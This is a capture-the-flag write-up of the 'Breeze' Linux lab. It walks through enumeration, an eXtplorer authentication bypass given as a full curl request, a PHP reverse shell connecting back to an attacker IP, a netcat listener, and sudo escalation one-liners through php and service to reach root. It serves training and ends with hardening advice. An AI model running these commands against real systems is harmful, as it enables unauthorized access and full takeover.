# BREEZE – Cybersecurity Lab

## 📌 Overview

Breeze is a hands-on Linux penetration testing lab focused on network enumeration, web directory discovery, eXtplorer vulnerability analysis, authentication bypass, PHP reverse shell exploitation, and Linux privilege escalation through misconfigured sudo permissions.

The objective was to identify exposed services, discover the eXtplorer file manager, exploit an authentication bypass vulnerability, obtain unauthorized access to the file management application, upload a PHP reverse shell, establish remote shell access as `www-data`, investigate sudo permissions, escalate privileges to the `harry` user, exploit a service command misconfiguration, and ultimately obtain root access.

## 🎯 Objectives

- Identify open ports and running services.
- Perform network enumeration using Nmap.
- Enumerate hidden web directories and files using DIRB.
- Discover the eXtplorer file management application.
- Investigate the eXtplorer authentication bypass vulnerability.
- Identify CVE-2023-54335.
- Bypass authentication using a crafted HTTP POST request.
- Capture and reuse the successful authentication cookie.
- Access the eXtplorer file manager.
- Upload a PHP reverse shell.
- Establish a reverse shell connection.
- Obtain initial access as the `www-data` user.
- Enumerate sudo permissions.
- Identify PHP execution privileges as the `harry` user.
- Perform privilege escalation using PHP.
- Investigate sudo permissions available to `harry`.
- Identify the service command misconfiguration.
- Escalate privileges to root.
- Retrieve the final flag.

## 🖥️ Lab Information

| Detail | Information |
| ------------------- | -------------------------------- |
| Machine Name | Breeze |
| Hostname | Unfold (as recorded in the report) |
| Target IP | `10.0.0.233` |
| Operating System | Linux |
| Domain | N/A |
| Initial Credentials | `harry` (recorded in the report) |
| Initial Shell User | `www-data` |
| Intermediate User | `harry` |
| Final Access | `root` |
| Web Server | Apache 2.4.56 |
| SSH Version | OpenSSH 8.4p1 Debian 5 |
| Web Application | eXtplorer |
| Main Services | SSH, HTTP |
| Open Ports | 22, 80 |
| Vulnerability | CVE-2023-54335 |

## 🛠️ Tools Used

- **Nmap** – Network and port scanning
- **DIRB** – Web directory enumeration
- **Curl** – HTTP request testing and authentication bypass
- **Cookie Manager** – Browser cookie modification
- **PHP** – Reverse shell development and command execution
- **Netcat** – Reverse shell listener
- **Python3** – Interactive TTY shell stabilization
- **Linux Commands** – User and filesystem enumeration
- **Sudo** – Privilege enumeration and escalation analysis

## 🔍 Methodology

### 1. Network Enumeration – Nmap

Performed a network scan against the target machine to identify open ports and running services.

```bash
nmap 10.0.0.233
```

Performed service version detection:

```bash
nmap 10.0.0.233 -p- -sC -sV
```

**Open ports identified:**

| Port | Service |
| ---- | ------- |
| 22 | SSH |
| 80 | HTTP |

**Service information:**

| Service | Version |
| ------- | ------------------------------- |
| SSH | OpenSSH 8.4p1 Debian 5 |
| HTTP | Apache 2.4.56 (Debian) |

The scan confirmed that the target was running Linux with SSH and HTTP services exposed.

### 2. Web Directory Enumeration – DIRB

Performed web directory enumeration to identify hidden directories and files.

```bash
dirb http://10.0.0.233 -w
```

DIRB used its default `common.txt` wordlist to discover accessible directories and files.

**Important finding:**

```text
/filemanager
```

The `/filemanager` directory was identified as an interesting target for further investigation.

### 3. eXtplorer Web Application Discovery

Accessed the discovered directory through the browser:

```yaml
http://10.0.0.233/filemanager
```

The webpage displayed an eXtplorer login interface.

eXtplorer is a web-based file management application that allows users to manage files and directories through a browser.

Further investigation focused on identifying potential authentication vulnerabilities in the application.

### 4. Vulnerability Identification – CVE-2023-54335

Through vulnerability research, identified a security vulnerability affecting eXtplorer.

**Identified vulnerability:**

```text
CVE-2023-54335
```

According to the lab report, the vulnerability allows authentication bypass through specially crafted login requests.

The vulnerability was investigated to determine whether authentication could be bypassed without providing a valid password.

### 5. Authentication Bypass – HTTP POST Request

Tested the eXtplorer login functionality by sending a crafted HTTP POST request to the application's login endpoint.

The request was sent without providing a password.

The application returned a successful authentication response.

**Important response:**

```json
{
  "action": "login",
  "message": "Login successful!",
  "error": "Login successful!",
  "success": true
}
```

The response also contained a session cookie in the HTTP `Set-Cookie` header.

This confirmed that the authentication bypass was successful.

### 6. Session Cookie Extraction

Captured the successful authentication cookie using Curl.

The response was saved into a local cookie file:

```bash
curl -i -c cookies.txt \
-X POST http://10.0.0.233/filemanager/index.php \
-H "X-Requested-With: XMLHttpRequest" \
-d "option=com_extplorer" \
-d "action=login" \
-d "type=extplorer" \
-d "username=admin" \
-d "lang=english"
```

**Discovered session cookie:**

```text
lcttcn29sie4c4frkvtl9q9102
```

The successful session cookie was required to access the protected file management interface.

### 7. Cookie Manipulation – Cookie Manager

Opened the browser's Cookie Manager extension to modify the existing session cookie.

The process involved:

1. Accessing the eXtplorer login page.
2. Opening the Cookie Manager extension.
3. Locating the existing eXtplorer cookie.
4. Replacing its value with the successfully obtained authentication cookie.
5. Saving the modified cookie.
6. Reloading the webpage.

After updating the session cookie, the browser successfully accessed the eXtplorer home page.

**Finding:**

Successfully bypassed the login interface and obtained access to the eXtplorer file manager.

### 8. PHP Reverse Shell Preparation

After obtaining access to the eXtplorer file manager, the next objective was to establish remote shell access.

Prepared a PHP reverse shell file.

The PHP reverse shell was configured with the attacker's IP address and the desired listening port.

**Listener configuration recorded in the report:**

```yaml
Attacker IP: 10.0.0.68
Listening Port: 1234
```

The reverse shell was prepared to connect back to the attacker's machine.

### 9. PHP Reverse Shell Upload

Used the eXtplorer file manager's upload functionality to upload the prepared PHP reverse shell.

The uploaded file was saved successfully.

After uploading the file, accessed it through the browser using its corresponding URL.

The PHP script executed on the target server and initiated a reverse connection to the attacker's machine.

### 10. Initial Shell Access – Netcat

Started a Netcat listener on the attacker's machine:

```bash
nc -lvnp 1234
```

After accessing the uploaded PHP reverse shell through the browser, a reverse connection was successfully established.

**Initial compromised user:**

```text
www-data
```

The connection confirmed successful remote code execution through the vulnerable eXtplorer application.

The target was running a Linux system with a reverse shell under the Apache web server account.

### 11. Interactive TTY Shell Stabilization

The initial reverse shell did not provide a fully interactive terminal.

Used Python3 to spawn a more interactive Bash shell.

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

This improved shell interaction and made further privilege enumeration easier.

### 12. Linux Privilege Enumeration – sudo -l

Investigated the sudo permissions available to the compromised `www-data` user.

Executed:

```bash
sudo -l
```

**Finding:**

The `www-data` user was permitted to execute the following command as the `harry` user without requiring a password:

```text
(harry) NOPASSWD: /usr/bin/php
```

This indicated a potentially dangerous sudo misconfiguration because PHP can execute system commands.

The permission provided an opportunity to escalate privileges from `www-data` to `harry`.

### 13. Privilege Escalation – www-data to harry

Used the permitted PHP executable to execute a shell command under the `harry` account.

Executed:

```bash
sudo -u harry /usr/bin/php -r 'system("/bin/sh -i");'
```

The command successfully launched a shell with the privileges of the `harry` user.

Verified the current user:

```bash
whoami
```

**Output:**

```text
harry
```

Successfully escalated access from `www-data` to `harry`.

### 14. Privilege Enumeration – harry User

Investigated the sudo permissions available to the `harry` user.

Executed:

```bash
sudo -l
```

**Finding:**

The `harry` user was permitted to execute the following service command without requiring a password:

```text
(ALL) NOPASSWD: /usr/sbin/service
```

The unrestricted use of the service command presented another privilege escalation opportunity.

Further investigation focused on the service executable and its ability to invoke other commands.

### 15. Privilege Escalation – Service Command

Investigated the service executable:

```bash
ls -l /usr/sbin/service
```

The report identified the service command as an executable owned by root.

The sudo configuration allowed the `harry` user to execute this command with root privileges.

Used the following command to obtain a root shell:

```bash
sudo service ../../bin/sh
```

The command successfully launched a shell with root privileges.

### 16. Root Access Verification

Verified the current user identity:

```bash
whoami
```

**Output:**

```text
root
```

Successfully obtained root access to the target machine.

The privilege escalation chain was completed through two separate sudo misconfigurations:

- `www-data` to `harry` using PHP.
- `harry` to `root` using the service command.

### 17. Final Flag Discovery

After obtaining root access, navigated to the root user's home directory.

```bash
cd /root
ls
```

Identified the final flag file:

```text
flag.txt
```

Read the file:

```bash
cat flag.txt
```

**Final Flag:**

```text
6d3801a26ae95cae9973b8f1c0a3eb44
```

Successfully retrieved the final flag and completed the Breeze lab.

## 📸 Screenshots

Recommended evidence to include:

1. Nmap initial port scan
2. Nmap service version detection
3. DIRB directory enumeration
4. Discovery of the `/filemanager` directory
5. eXtplorer login page
6. CVE-2023-54335 vulnerability research
7. Crafted HTTP POST authentication request
8. Successful authentication response
9. Extracted session cookie
10. Cookie Manager configuration
11. Modified authentication cookie
12. Successful eXtplorer dashboard access
13. PHP reverse shell preparation
14. Reverse shell upload through eXtplorer
15. Netcat listener configuration
16. Successful reverse shell connection as `www-data`
17. Python TTY shell stabilization
18. sudo -l output for `www-data`
19. PHP privilege escalation to `harry`
20. Successful `harry` shell access
21. sudo -l output for `harry`
22. Service command privilege escalation
23. Root access verification
24. Final flag discovery

## 📚 Key Skills Demonstrated

- Network Enumeration
- Nmap Port Scanning
- Service Version Detection
- Web Directory Enumeration
- DIRB
- Web Application Security
- eXtplorer Security Analysis
- CVE Research
- Authentication Bypass
- HTTP POST Request Analysis
- Curl
- Session Cookie Extraction
- Cookie Manipulation
- PHP Reverse Shell
- File Upload Vulnerability Analysis
- Netcat
- Reverse Shell Management
- Python TTY Shell Stabilization
- Linux User Enumeration
- Sudo Permission Analysis
- PHP Command Execution
- Linux Privilege Escalation
- Service Command Misconfiguration
- Root Access Verification
- Post-Exploitation
- Security Documentation

## ⚠️ Security Findings

| Finding | Security Impact |
| -------------------------------------- | ------------------------------------------- |
| Exposed eXtplorer application | Provides an attack surface for unauthorized access |
| Authentication bypass vulnerability | Allows access without valid authentication |
| Reusable authenticated session cookie | May enable unauthorized session access |
| Unrestricted PHP sudo permission | Allows privilege escalation to another user |
| Unrestricted sudo access to service | Can lead to root privilege escalation |
| Weak privilege separation | Enables complete compromise of the target system |

## 🔐 Security Recommendations

- Keep eXtplorer updated to a secure version.
- Apply security patches for known authentication vulnerabilities.
- Enforce proper authentication and session validation.
- Regenerate session identifiers after successful authentication.
- Protect session cookies using appropriate security attributes.
- Restrict file upload functionality.
- Validate uploaded files and prevent execution of untrusted PHP scripts.
- Follow the principle of least privilege.
- Avoid granting unrestricted PHP execution through sudo.
- Restrict service command execution to explicitly required operations.
- Regularly audit sudoers configurations.
- Monitor suspicious file uploads and reverse shell activity.
- Implement centralized logging and endpoint monitoring.

## ⚠️ Disclaimer

This project was performed in a controlled cybersecurity training environment for educational purposes.

The techniques demonstrated are intended for authorized penetration testing, security research, and vulnerability assessment.

All security testing should be conducted only on systems you own or have explicit authorization to assess.

## 👨‍💻 Author

**Kiran Ginjupalli**

Aspiring Cybersecurity Professional | VAPT | Linux Security
